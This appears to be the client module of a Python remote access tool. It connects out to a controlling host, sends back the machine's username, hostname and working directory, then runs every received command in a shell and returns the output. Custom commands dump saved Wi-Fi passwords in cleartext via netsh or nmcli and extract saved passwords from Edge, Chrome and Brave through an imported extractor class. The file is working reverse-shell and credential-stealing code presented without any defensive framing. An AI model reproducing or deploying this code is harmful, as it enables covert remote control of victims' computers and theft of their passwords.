from .TCPParent import *
from .Constants import *
from .browser_password_extractor import *
import socket
import subprocess
from typing import Literal
import json
import sys
import os
from colorama import Fore, init
import platform

init(autoreset=True)


__all__ = ["TCPClient"]


class TCPClient(TCPParent):
    def __init__(self, IP: str, PORT: int) -> None:
        super().__init__(IP, PORT)
        self.__IP = IP
        self.__PORT = int(PORT)
        self.__socket: socket.socket = self.__getVars("__socket")

    def listen(self) -> None:
        try:
            self.__socket.connect((self.__IP, self.__PORT))
            current_dir = os.getcwd()
            username = os.getlogin()
            hostname = socket.gethostname()

            json_data = json.dumps(
                {"pwd": current_dir, "username": username, "hostname": hostname}
            )

            self.__socket.send(f"x-t{json_data}".encode())
            if not "--set-gui" in sys.argv:
                sys.stdout.write(
                    generalPrint(
                        "*",
                        "Connection Successful",
                        f"""    {self.__IP}:{self.__PORT}\n    http://{self.__IP}:{self.__PORT}""",
                    )
                )

            self.__handleCommand()
        except ConnectionRefusedError:
            self.__printErrorAndExit(
                f"Cannot connect to the Host '{self.__IP}:{self.__PORT}'. Host Refused to Connect",
                "ConnectionRefusedError",
            )
        except ConnectionAbortedError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Aborted",
                "ConnectionAbortedError",
            )
        except ConnectionResetError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'. Connection Reset",
                "ConnectionResetError",
            )
        except ConnectionError:
            self.__printErrorAndExit(
                f"Cannot connect to the IP '{self.__IP}:{self.__PORT}'",
                "ConnectionError",
            )
        # except Exception as e:
        #     self.__printErrorAndExit(f"{e}", "Unhandled Error")

    def __handleCommand(self):
        while True:
            response = self.read(self.__socket)
            if response:
                self.styled_print(
                    f"{Fore.CYAN}{response}", "Command Received ->", "okay", 1
                )
                if response.strip().startswith("!"):
                    response = response.lstrip().removeprefix("!")
                    
                if (
                    response in EXTERNAL_COMMANDS
                    or response.split(" ")[0] in EXTERNAL_COMMANDS
                ):
                    self.__handleExternalCommands(response)
                elif (
                    response in INTERNAL_COMMANDS
                    or response.split(" ")[0] in INTERNAL_COMMANDS
                ):
                    self.__handleInternalCommands(response)
                elif (
                    response in GENERAL_COMMANDS
                    or response.split(" ")[0] in GENERAL_COMMANDS
                ):
                    self.__handleGeneralCommands(response)
                elif (
                    response in CUSTOM_COMMANDS
                    or response.split(" ")[0] in CUSTOM_COMMANDS
                ):
                    self.__handleCustomCommands(response)
                else:
                    print(response)
                    self.execute_shell(response, True)

    def __handleInternalCommands(self, command: str):
        if command.lower() == "clean":
            self.terminalClean("clean")
            self.send()
        else:
            self.execute_shell(command, True)

    def __handleExternalCommands(self, command: str):
        if command == "pwd":
            self.send(os.getcwd())
        elif command.startswith("cd "):
            path = command.removeprefix("cd ").strip()
            try:
                os.chdir(path)
                self.send(os.getcwd())
            except Exception as e:
                self.send(f"{e}", "error")

    def __handleGeneralCommands(self, response: str):
        if response.lower() == "exit":
            try:
                self.send(MOD_IDENTIFIER["exited"])
                self.close()
                print(self.endingStatement)
                sys.exit(0)
            except Exception as e:
                print(e)

    def __handleCustomCommands(self, response: str):
        isWindows = platform.system() == "Windows"
        if response == "List-WiFi":
            if isWindows:
                response = "netsh wlan show profile"
            else:
                response = "nmcli connection show"
            self.execute_shell(response, True)
        elif response.strip().startswith("Get-WiFi"):
            ssid = response.removeprefix("Get-WiFi ")
            if isWindows:
                response = f"netsh wlan show profile {ssid} key=clear"
            else:
                response = f"nmcli --show-secrets connection show {ssid} | grep 802-11-wireless-security.psk:"
            self.execute_shell(response, True)
        elif response == "Browser-Password":
            if isWindows:
                output = {}
                password = BrowserPasswordExtractor()

                output["Edge"] = password(*password.getLocalPath(("Microsoft", "Edge")))
                output["Chrome"] = password(
                    *password.getLocalPath(("Google", "Chrome"))
                )
                output["Brave"] = password(
                    *password.getLocalPath(("BraveSoftware", "Brave-Browser"))
                )

                self.send(json.dumps(output))
            else:
                output = {"message": "Supports only windows for now"}
                self.send(json.dumps(output))
        return

    def execute_shell(self, command: str, send: bool = False) -> tuple[bytes, bytes]:
        """Execute shell commands using subprocess module.

        Args:
            command (str): Command to execute
            send (bool, optional): True for sending socket response else false. Defaults to False.

        Returns:
            tuple[bytes, bytes]: Output and Error output.
        """
        process = subprocess.Popen(
            command,
            shell=True,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        output, error = process.communicate()
        process.stdin.close()
        process.stdout.close()
        process.stderr.close()

        if send:
            if output != b"":
                self.send(output.decode(), "success")
            elif error != b"":
                self.send(error.decode(), "error")
            else:
                self.send()
        return output, error

    def __ShandleExternalCommand(self, response: str):
        isWindows = platform.system() == "Windows"
        if response.strip() == "List-WiFi":
            if isWindows:
                response = "netsh wlan show profile"
            else:
                response = "nmcli connection show"
        elif response.strip().startswith("Get-WiFi"):
            ssid = response.removeprefix("Get-WiFi ")
            if isWindows:
                response = f"netsh wlan show profile {ssid} key=clear"
            else:
                response = f"nmcli --show-secrets connection show {ssid} | grep 802-11-wireless-security.psk:"
        elif response.lower() == "browser-password":
            self.send('{"age": 12}')
            return
        process = subprocess.Popen(
            response,
            shell=True,
            stdin=subprocess.PIPE,
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
        )
        output, error = process.communicate()
        process.stdin.close()
        process.stdout.close()
        process.stderr.close()
        if output != b"":
            self.send(output.decode())
        elif error != b"":
            self.send(error.decode(), "error")
        else:
            self.send()

    def close(self) -> None:
        try:
            self.__socket.close()
        except OSError:
            ...

    def send(
        self,
        message: str = "",
        status: Literal["success", "error"] = "success",
        printSuccess: bool = False,
    ) -> bool:
        color = Fore.LIGHTRED_EX if status == "error" else ""
        mod = MOD_IDENTIFIER.get(status, "")
        message = mod + color + message
        status = super().send(self.__socket, message, printSuccess)
        if status:
            self.styled_print(
                f"{Fore.CYAN}\n{message.removeprefix(mod)}", "Response Sent", "okay", 1
            )
            return True
        self.styled_print(
            f"{Fore.CYAN}Failed to send response back.",
            "Response Failed ->",
            "error",
            1,
        )
        return False

    def __getVars(self, var_name: str, parentID: str = "_TCPParent") -> str:
        return getattr(self, f"{parentID}{var_name}")

    def __printErrorAndExit(self, message: str, heading: str | None = None) -> None:
        self.styled_print(message, heading, "error")
        self.__socket.close()
        sys.exit(1)
